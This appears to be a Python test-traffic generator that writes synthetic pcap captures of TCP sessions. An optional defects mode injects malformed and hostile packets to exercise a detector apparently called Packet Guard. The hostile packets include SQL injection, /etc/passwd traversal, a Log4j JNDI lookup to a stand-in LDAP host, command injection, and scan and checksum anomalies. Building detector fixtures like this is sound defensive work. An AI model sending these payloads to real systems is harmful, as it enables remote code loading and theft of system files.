import struct, sys, random, ipaddress, zlib


def _sum(b, acc=0):
    b = b + b"\x00" * (len(b) % 2)
    for i in range(0, len(b), 2): acc += (b[i] << 8) | b[i + 1]
    return acc


def _fold(a):
    while a >> 16: a = (a & 0xFFFF) + (a >> 16)
    return (~a) & 0xFFFF


DEFECTS = ("ttl0", "land", "sqli", "traversal", "log4j", "cmdinj", "trailer", "xmas", "null-scan", "bad-ip-checksum", "bad-tcp-checksum", "truncated")


def frame(src, dst, sport, dport, flags, payload=b"", proto=6, defect=None):
    """Ethernet/IPv4 frame with valid checksums unless `defect` asks otherwise (defects exist only to exercise Packet Guard)."""
    if defect in ("sqli", "traversal", "log4j", "cmdinj"):
        payload = {"sqli": b"GET /?id=1 UNION SELECT user,pass FROM users HTTP/1.1\r\n\r\n", "traversal": b"GET /../../../../etc/passwd HTTP/1.1\r\n\r\n",
                   "log4j": b"GET / HTTP/1.1\r\nX-Api: ${jndi:ldap://x/a}\r\n\r\n", "cmdinj": b"GET /?c=1;cat /etc/passwd HTTP/1.1\r\n\r\n"}[defect]
    if defect == "xmas": flags = 0x29
    if defect == "null-scan": flags = 0
    if defect == "land": dst = src
    s4, d4 = ipaddress.IPv4Address(src).packed, ipaddress.IPv4Address(dst).packed
    if proto == 6:
        l4 = struct.pack("!HHIIBBHHH", sport, dport, 1, 1, 5 << 4, flags, 65535, 0, 0) + payload
        ck = _fold(_sum(s4 + d4, 6 + len(l4)) + _sum(l4)); ck ^= 0xFFFF if defect == "bad-tcp-checksum" else 0
        l4 = l4[:16] + struct.pack("!H", ck) + l4[18:]
    else:
        l4 = struct.pack("!HHHH", sport, dport, 8 + len(payload), 0) + payload
        ck = _fold(_sum(s4 + d4, 17 + len(l4)) + _sum(l4)) or 0xFFFF; l4 = l4[:6] + struct.pack("!H", ck) + l4[8:]
    ip = bytearray(struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(l4), 0, 0, 0 if defect == "ttl0" else 64, proto, 0, s4, d4))
    ck = _fold(_sum(bytes(ip))); ip[10:12] = struct.pack("!H", (ck ^ 0xFFFF) if defect == "bad-ip-checksum" else ck)
    out = b"\x00" * 6 + b"\x11" * 6 + b"\x08\x00" + bytes(ip) + l4
    if defect == "trailer": out += b"EXTRA-HIDDEN-BYTES-" * 4
    if defect == "truncated": out = out[:-max(10, len(l4) // 2)]
    return out


def write_pcap(path, frames):  # frames: [(ts, bytes)]
    with open(path, "wb") as f:
        f.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
        for ts, fr in frames: f.write(struct.pack("<IIII", int(ts), int((ts % 1) * 1e6), len(fr), len(fr)) + fr)


def demo(path="demo.pcap", sessions=20, seed=1, defects=False):
    r = random.Random(seed); fr, t = [], 1_700_000_000.0
    for i in range(sessions):
        c, s, sp, dp = f"10.0.0.{r.randint(2, 50)}", "10.0.1.10", r.randint(20000, 60000), r.choice([80, 443, 22])
        sent, k0 = set(), (c, sp)
        seq = [(c, s, sp, dp, 0x02), (s, c, dp, sp, 0x12), (c, s, sp, dp, 0x10)] + [(c, s, sp, dp, 0x18) if k % 2 == 0 else (s, c, dp, sp, 0x18) for k in range(r.randint(4, 30))] + [(c, s, sp, dp, 0x11), (s, c, dp, sp, 0x11)]
        for a, b, x, y, fl in seq:
            t += r.uniform(0.001, 0.2); opener = {80: b"GET /index.html HTTP/1.1\r\nHost: example.test\r\n\r\n", 443: b"\x16\x03\x03\x00\x30" + bytes(r.randrange(256) for _ in range(48)), 22: b"SSH-2.0-OpenSSH_9.6\r\n"}
            body = opener[y] if (fl & 0x08 and a == c and y in opener and k0 not in sent) else (b"x" * r.randint(1, 900) if fl & 0x08 else b""); sent.add(k0) if fl & 0x08 else None
            fr.append((t, frame(a, b, x, y, fl, body)))
    if defects:
        for k, d in enumerate(DEFECTS):
            t += 0.5; fr.append((t, frame(f"198.51.100.{150 + k}", "10.0.1.10", 40000 + k, 80, 0x18, b"GET / HTTP/1.1\r\n\r\n", defect=d)))
    write_pcap(path, fr); return len(fr)


if __name__ == "__main__":
    print(demo(sys.argv[1] if len(sys.argv) > 1 else "demo.pcap", defects="--defects" in sys.argv), "packets written")
